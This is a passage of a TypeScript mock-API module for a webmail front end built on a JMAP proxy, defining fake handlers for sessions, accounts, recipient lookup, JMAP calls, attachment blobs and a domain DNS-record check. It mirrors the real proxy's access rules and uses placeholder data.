  const resolveDraft = (ref: string): MockEmail | undefined => {
    if (ref.startsWith('#')) {
      const cid = ref.slice(1)
      // 同一批次里 Email/set 刚创建的草稿：按 created 映射找
      const local = lastCreatedDraftIds[cid]
      return local ? alive(local) : undefined
    }
    return alive(ref)
  }

  for (const [cid, body] of Object.entries(create ?? {})) {
    const draft = body.emailId ? resolveDraft(body.emailId) : undefined
    if (!draft) {
      notCreated[cid] = { type: 'urn:ietf:params:jmap:submission:invalidDraftId' }
      continue
    }
    if (!body.identityId) {
      notCreated[cid] = { type: 'urn:ietf:params:jmap:submission:unknownIdentity' }
      continue
    }
    // 草稿移出 Drafts、进 Sent
    draft.mailboxIds = { [MB.sent]: true }
    draft.keywords = storedKeywords({ ...(draft.keywords ?? {}), '\\Seen': true })
    created[cid] = { id: `sub-${genId().slice(-8)}`, emailId: draft.id, identityId: body.identityId, queueId: `1${genId().slice(0, 6)}`, status: 'pending' }
    lastCreatedDraftIds[cid] = draft.id

    const destroyAfter = args.onSuccessDestroyEmail as string[] | undefined
    if (destroyAfter?.length) {
      for (const ref of destroyAfter) {
        const e = ref.startsWith('#') ? alive(lastCreatedDraftIds[ref.slice(1)] ?? ref) : alive(ref)
        if (e) emails = emails.filter((x) => x.id !== e.id)
      }
    }
    const updateAfter = args.onSuccessUpdateEmail as Record<string, Record<string, unknown>> | undefined
    if (updateAfter) {
      for (const [ref, patch] of Object.entries(updateAfter)) {
        const e = resolveDraft(ref)
        if (!e) continue
        if (patch.mailboxIds) e.mailboxIds = patch.mailboxIds as Record<Id, boolean>
        if (patch.keywords) e.keywords = storedKeywords(patch.keywords as Record<string, boolean | null>)
      }
    }
  }
  emailState = nextState()
  return { accountId, oldState, newState: emailState, created, updated: {}, destroyed: [], notCreated, notDestroyed: [] }
}

/** Email/set.create 出来的草稿 id，供同批次 EmailSubmission/set 的 `#cid` 解析 */
const lastCreatedDraftIds: Record<string, Id> = {}

/* ------------------------------ mock 注册 ------------------------------ */

defineMock([
  {
    method: 'GET',
    // 固定路径必须先于 :id 注册
    url: '/mail/session',
    handler: () => ({
      username: people.me.email,
      // 全部指向本站代理；不含 eventSourceUrl（一期无推送）
      apiUrl: `${BASE}/mail/jmap`,
      // 代理按部署配置补的主机名（第三方客户端配置页用），mock 给同源形状
      imapHost: 'mail.nexmail.dev',
      smtpHost: 'mail.nexmail.dev',
      // 代理自己的单附件上限（mail.max_attachment_mb=25）：撰写框靠它做上传前拦截
      maxAttachmentBytes: 25 * 1024 * 1024,
      uploadUrl: `${BASE}/mail/blob/{accountId}`,
      // 与后端代理改写的形状保持一致（internal/mail/jmap/jmap.go 的 ProxyDownloadURL）：
      // type 里带斜杠，只能放 query，否则前端展开出来的地址与真代理路由对不上，mock 就永远测不到真实形状。
      downloadUrl: `${BASE}/mail/blob/{accountId}/{blobId}?type={type}&name={name}`,
      capabilities: {
        'urn:ietf:params:jmap:core': { maxSize: 20_971_520, maxConcurrentUploads: 4, maxUploadSize: 20_971_520, maxCallsInRequest: 16, maxObjectsInGet: 256, maxObjectsInSet: 128 },
        'urn:ietf:params:jmap:mail': {},
        'urn:ietf:params:jmap:submission': { maxSendSize: 20_971_520, supportedEmailExtensions: [] },
        'urn:ietf:params:jmap:vacationresponse': {},
      },
      accounts: {
        [ACCOUNT_ID]: {
          id: ACCOUNT_ID,
          name: people.me.email,
          isPersonal: true,
          isDelegated: false,
          quota: 5 * 1024 * 1024 * 1024,
          accountCapabilities: { 'urn:ietf:params:jmap:mail': {}, 'urn:ietf:params:jmap:submission': {}, 'urn:ietf:params:jmap:vacationresponse': {} },
        },
      },
      primaryAccounts: {
        'urn:ietf:params:jmap:mail': ACCOUNT_ID,
        'urn:ietf:params:jmap:submission': ACCOUNT_ID,
        'urn:ietf:params:jmap:vacationresponse': ACCOUNT_ID,
      },
      state: mailboxesState,
    }),
  },
  {
    method: 'GET',
    url: '/mail/accounts',
    handler: () => [
      {
        // 故意把「没开通的行」排在第一位：页面必须跳过它去用第二条，
        // 否则 firstUsableAccount 这条分支在开发态根本练不到（后端 View 的 provisioned 就是白名单判据）。
        id: '1880000000000000102',
        email: 'newbie@nexmail.dev',
        stalwartAccountId: '',
        provisioned: false,
        displayName: '还没开通的同事',
        quotaMb: 5120,
        status: '1',
      },
      {
        id: '1880000000000000101',
        email: people.me.email,
        // 字段名照后端 View（dto.go 的 stalwartAccountId）：实测上游账号对象 id 就是它的 JMAP accountId
        stalwartAccountId: ACCOUNT_ID,
        provisioned: true,
        displayName: people.me.name ?? '',
        quotaMb: 5120,
        status: '1',
      },
    ],
  },
  {
    method: 'GET',
    // 收件人补全走邮箱台账，不走后台用户表：与 GET /mail/recipients 的真实契约同形状
    // （只有 email/displayName，没有用户 id、没有凭据）。
    url: '/mail/recipients',
    handler: ({ query }) => {
      const kw = String(query.keyword ?? '').toLowerCase()
      const limit = Number(query.limit) > 0 ? Number(query.limit) : 20
      return (['me', 'li', 'wang', 'qa'] as const)
        .map((k) => people[k])
        .filter((p) => !kw || (p.email ?? '').toLowerCase().includes(kw) || (p.name ?? '').toLowerCase().includes(kw))
        .slice(0, limit)
        .map((p) => ({ email: p.email, displayName: p.name ?? '' }))
    },
  },
  {
    method: 'POST',
    url: '/mail/jmap',
    handler: ({ body }) => {
      const req = body as JmapRequest
      if (!req?.methodCalls?.length) return mockError(400, 'empty methodCalls')
      // 与真代理同规（internal/mail/jmap/rewrite.go 的 ParseRequest + handlers.go 的 resolveAll）：
      // 管理面对象从数据面一律 403；每个方法调用都必须带 accountId，且必须同属一把凭据。
      // mock 不拦这两条，前端就会写出线上被拒的请求，mock 也就失去了意义。
      if ((req.using ?? []).some((u) => String(u).toLowerCase().startsWith('urn:stalwart:'))) {
        return mockError(403, 'forbidden management urn')
      }
      for (const [method, args] of req.methodCalls) {
        const name = String(method ?? '')
        if (name.toLowerCase().startsWith('x:')) return mockError(403, 'forbidden management method')
        if (!args || typeof (args as { accountId?: unknown }).accountId !== 'string') {
          return mockError(400, 'accountId is required for every method call')
        }
        if ((args as { accountId: string }).accountId !== ACCOUNT_ID) {
          return mockError(403, 'forbidden account')
        }
      }
      const methodResponses = req.methodCalls.map(([method, args, callId]) => {
        try {
          return [method, dispatch(method, args ?? {}), callId]
        } catch (e) {
          // 与真机一致：不认识的筛选条件回方法层 unsupportedFilter，而不是把结果悄悄清空
          if (e instanceof UnsupportedFilterError) return [method, { type: 'unsupportedFilter', description: e.filterName }, callId]
          return [method, { type: 'serverError', detail: e instanceof Error ? e.message : String(e) }, callId]
        }
      })
      // 原样 JMAP 响应：不套 {code,data}，由 handler 返回后由 adapter 包一层，
      // 前端拦截器再把 data 解出来，得到与真实代理一致的形状。
      const res: JmapResponse = { methodResponses: methodResponses as JmapResponse['methodResponses'], sessionId: ACCOUNT_ID, createdIds: {}, accountSessionState: {} }
      return res
    },
  },
  {
    method: 'POST',
    url: '/mail/blob/:accountId',
    handler: ({ params, body, query }) => {
      if (params.accountId !== ACCOUNT_ID) return mockError(403, 'forbidden blob account')
      const size = typeof body === 'object' && body && 'size' in (body as Record<string, unknown>) ? Number((body as { size?: number }).size ?? 0) : 1024
      // 真实代理按 query 收 type/name（见 internal/mail/jmap/handlers.go），mock 照同样形状回
      return {
        blobId: `blob-${genId().slice(-10)}`,
        size,
        type: query.type || 'application/octet-stream',
        name: query.name || 'attachment',
      }
    },
  },
  {
    // 注意：<a href> 直接走浏览器，不经过 axios adapter，所以这条只在真实代理下有意义
    method: 'GET',
    url: '/mail/blob/:accountId/:blobId',
    handler: ({ params, query }) => ({ blobId: params.blobId, type: query.type ?? 'application/octet-stream', name: query.name ?? null, note: 'mock 不返回二进制，附件下载请用真实代理' }),
  },
  {
    method: 'POST',
    url: '/maildomains/:id/check',
    handler: ({ params }) => {
      const dom = `partner-${params.id.slice(-3)}.example`
      // 形状严格照 internal/mail/dnscheck.Item：kind 大写、found 是布尔、records 是实际记录、hint 是字符串。
      // 原先这里自造了 pass 字段、把 found 当字符串，mock 全绿但接真后端会 TypeError。
      const items = [
        { kind: "MX", host: dom, expect: "至少一条 MX 记录，如 10 mail." + dom, found: true, records: ["10 mail." + dom], hint: "" },
        { kind: "SPF", host: dom, expect: "一条 TXT：v=spf1 …", found: true, records: ["v=spf1 ip4.203.0.113.7 -all"], hint: "" },
        {
          kind: "DKIM",
          host: "mx._domainkey." + dom,
          expect: "TXT：v=DKIM1; k=rsa; p=<公钥>",
          found: false,
          records: [],
          hint: "未查到 DKIM TXT。请在 mx._domainkey 添加控制台导出的公钥记录。",
        },
        {
          kind: "DMARC",
          host: "_dmarc." + dom,
          expect: "TXT：v=DMARC1; p=none|quarantine|reject; rua=mailto:…",
          found: false,
          records: [],
          hint: "缺 DMARC，出站域名容易被伪造。先以 p=none 观察一周再收紧。",
        },
        { kind: "MTA-STS", host: "_mta-sts." + dom, expect: "TXT：v=STSv1; id=<版本号>", found: true, records: ["v=STSv1; id=20260301T000000Z"], hint: "" },
        { kind: "TLSRPT", host: "_smtp._tls." + dom, expect: "TXT：v=TLSRPTv1; rua=mailto:…", found: false, records: [], hint: "缺 TLS 报告回收地址，证书降级发生时无从知晓。" },
        {
          kind: "PTR",
          host: "203.0.113.7",
          expect: "反向解析指向发信主机名（如 mail." + dom + "）",
          found: false,
          records: ["pool-203-0.113-7.isp.example"],
          hint: "反向解析与主机名不一致，部分收件方会因此退信。",
        },
      ]
      return { items }
    },
  },
])
